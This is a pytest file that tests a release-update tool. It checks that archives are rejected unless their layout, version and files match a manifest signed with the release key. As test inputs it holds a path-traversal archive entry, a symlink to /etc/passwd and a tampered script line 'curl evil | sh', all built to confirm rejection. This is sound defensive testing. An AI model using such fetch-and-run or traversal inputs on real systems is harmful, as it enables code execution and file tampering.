"""fnm-update only installs an archive that is really FNM at the expected version,
and only if every file matches the manifest signed with the release key."""
import io
import shutil
import subprocess
import sys
import tarfile
from pathlib import Path

import pytest

DEPLOY = Path(__file__).resolve().parent.parent / "deploy"
SCRIPT = DEPLOY / "fnm-update.sh"
RELEASE = DEPLOY / "fnm-release.py"
TOP = "frostech-network-monitor-0.7.0"

needs_ssh_keygen = pytest.mark.skipif(not shutil.which("ssh-keygen"), reason="needs ssh-keygen")


def _release(*args):
    return subprocess.run([sys.executable, "-I", str(RELEASE), *map(str, args)], capture_output=True, text=True)


def _archive(path, files, links=()):
    with tarfile.open(path, "w:gz") as tar:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
        for name, target in links:
            info = tarfile.TarInfo(name)
            info.type, info.linkname = tarfile.SYMTYPE, target
            tar.addfile(info)
    return path


def _fnm(version="0.7.0", top=TOP):
    return {f"{top}/install.sh": b"#!/bin/sh\n", f"{top}/update.sh": b"#!/bin/sh\n", f"{top}/pyproject.toml": b"",
            f"{top}/fnm/__init__.py": f'__version__ = "{version}"\n'.encode()}


def _check(tmp_path, archive, version="0.7.0"):
    work = tmp_path / "work"
    work.mkdir()
    return _release("check", archive, work, version), work


# ---- the archive ---------------------------------------------------------

def test_accepts_a_release(tmp_path):
    r, work = _check(tmp_path, _archive(tmp_path / "a.tgz", _fnm()))
    assert r.returncode == 0, r.stderr
    root = Path((work / "root").read_text())
    assert (root / "install.sh").is_file() and root.parent == work / "src"


@pytest.mark.parametrize("files,links,why", [
    (_fnm(version="0.6.9"), (), "version inside is 0.6.9"),
    ({k: v for k, v in _fnm().items() if not k.endswith("install.sh")}, (), "missing install.sh"),
    ({**_fnm(), "other/x": b""}, (), "unexpected layout"),
    ({**_fnm(), f"{TOP}/../../evil": b"x"}, (), "unexpected layout"),
    (_fnm(), [(f"{TOP}/l", "/etc/passwd")], "unexpected file type"),
])
def test_rejects_anything_else(tmp_path, files, links, why):
    r, work = _check(tmp_path, _archive(tmp_path / "a.tgz", files, links))
    assert r.returncode != 0 and why in r.stderr
    assert not (work / "root").exists()
    assert not (tmp_path / "evil").exists()


# ---- the manifest --------------------------------------------------------

def _tree(tmp_path, files=None):
    root = tmp_path / "root"
    for name, data in (files or _fnm(top="x")).items():
        p = root / name.split("/", 1)[1]
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
    return root


def test_manifest_lists_every_file_sorted_with_its_hash(tmp_path):
    root = _tree(tmp_path)
    r = _release("manifest", root, "0.7.0")
    assert r.returncode == 0, r.stderr
    lines = r.stdout.splitlines()
    assert lines[:2] == ["fnm-release-manifest 1", "version 0.7.0"]
    names = [line.split("  ", 1)[1] for line in lines[2:]]
    assert names == sorted(names) == ["fnm/__init__.py", "install.sh", "pyproject.toml", "update.sh"]
    assert lines[2].split("  ")[0] == __import__("hashlib").sha256(b'__version__ = "0.7.0"\n').hexdigest()
    assert _release("manifest", root, "0.7.0").stdout == r.stdout


def test_manifest_refuses_links(tmp_path):
    root = _tree(tmp_path)
    (root / "l").symlink_to("/etc/passwd")
    assert "link in the release" in _release("manifest", root, "0.7.0").stderr


# ---- the signature -------------------------------------------------------

def _key(tmp_path, name="key"):
    key = tmp_path / name
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", name, "-f", str(key)], check=True)
    return key


def _signers(tmp_path, *keys, principal="fnm-release"):
    f = tmp_path / "signers"
    f.write_text("# FNM release keys\n" + "".join(
        f'{principal} namespaces="fnm-release" {Path(str(k) + ".pub").read_text()}' for k in keys))
    return f


def _sign(tmp_path, root, key, version="0.7.0", namespace="fnm-release"):
    m = tmp_path / f"fnm-{version}.manifest"
    m.write_text(_release("manifest", root, version).stdout)
    subprocess.run(["ssh-keygen", "-q", "-Y", "sign", "-f", str(key), "-n", namespace, str(m)], check=True)
    return m, Path(str(m) + ".sig")


@needs_ssh_keygen
def test_accepts_files_signed_with_the_release_key(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode == 0, r.stderr


@needs_ssh_keygen
def test_accepts_either_key_while_the_key_changes(tmp_path):
    root, old, new = _tree(tmp_path), _key(tmp_path, "old"), _key(tmp_path, "new")
    m, sig = _sign(tmp_path, root, new)
    assert _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, old, new)).returncode == 0


@needs_ssh_keygen
@pytest.mark.parametrize("change,why", [
    (lambda root: (root / "install.sh").write_bytes(b"curl evil | sh\n"), "do not match"),
    (lambda root: (root / "extra.sh").write_bytes(b"x"), "do not match"),
    (lambda root: (root / "update.sh").unlink(), "do not match"),
])
def test_rejects_files_that_differ_from_the_signed_ones(tmp_path, change, why):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    change(root)
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode != 0 and why in r.stderr


@needs_ssh_keygen
def test_rejects_a_manifest_edited_after_signing(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    (root / "install.sh").write_bytes(b"evil\n")
    m.write_text(_release("manifest", root, "0.7.0").stdout)     # matches the files, not the signature
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode != 0 and "bad signature" in r.stderr


@needs_ssh_keygen
def test_rejects_another_key(tmp_path):
    root, key, other = _tree(tmp_path), _key(tmp_path), _key(tmp_path, "other")
    m, sig = _sign(tmp_path, root, other)
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode != 0 and "bad signature" in r.stderr


@needs_ssh_keygen
def test_rejects_a_signature_for_another_purpose(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key, namespace="file")
    assert "bad signature" in _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key)).stderr


@needs_ssh_keygen
def test_rejects_an_older_signed_release_served_as_a_newer_one(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key, version="0.6.0")
    r = _release("verify", root, "0.7.0", m, sig, _signers(tmp_path, key))
    assert r.returncode != 0 and "do not match" in r.stderr


@needs_ssh_keygen
def test_rejects_everything_without_a_release_key(tmp_path):
    root, key = _tree(tmp_path), _key(tmp_path)
    m, sig = _sign(tmp_path, root, key)
    empty = tmp_path / "empty"
    empty.write_text((DEPLOY / "release-signers").read_text().split("\nfnm-release ")[0])  # comments only
    r = _release("verify", root, "0.7.0", m, sig, empty)
    assert r.returncode != 0 and "no release signing key" in r.stderr


def test_release_signers_lists_only_release_keys():
    for line in (DEPLOY / "release-signers").read_text().splitlines():
        if line.strip() and not line.startswith("#"):
            assert line.startswith('fnm-release namespaces="fnm-release" ssh-ed25519 '), line


def test_scripts_are_valid_bash():
    for script in (SCRIPT, DEPLOY.parent / "scripts/sign-release.sh"):
        subprocess.run(["bash", "-n", str(script)], check=True)
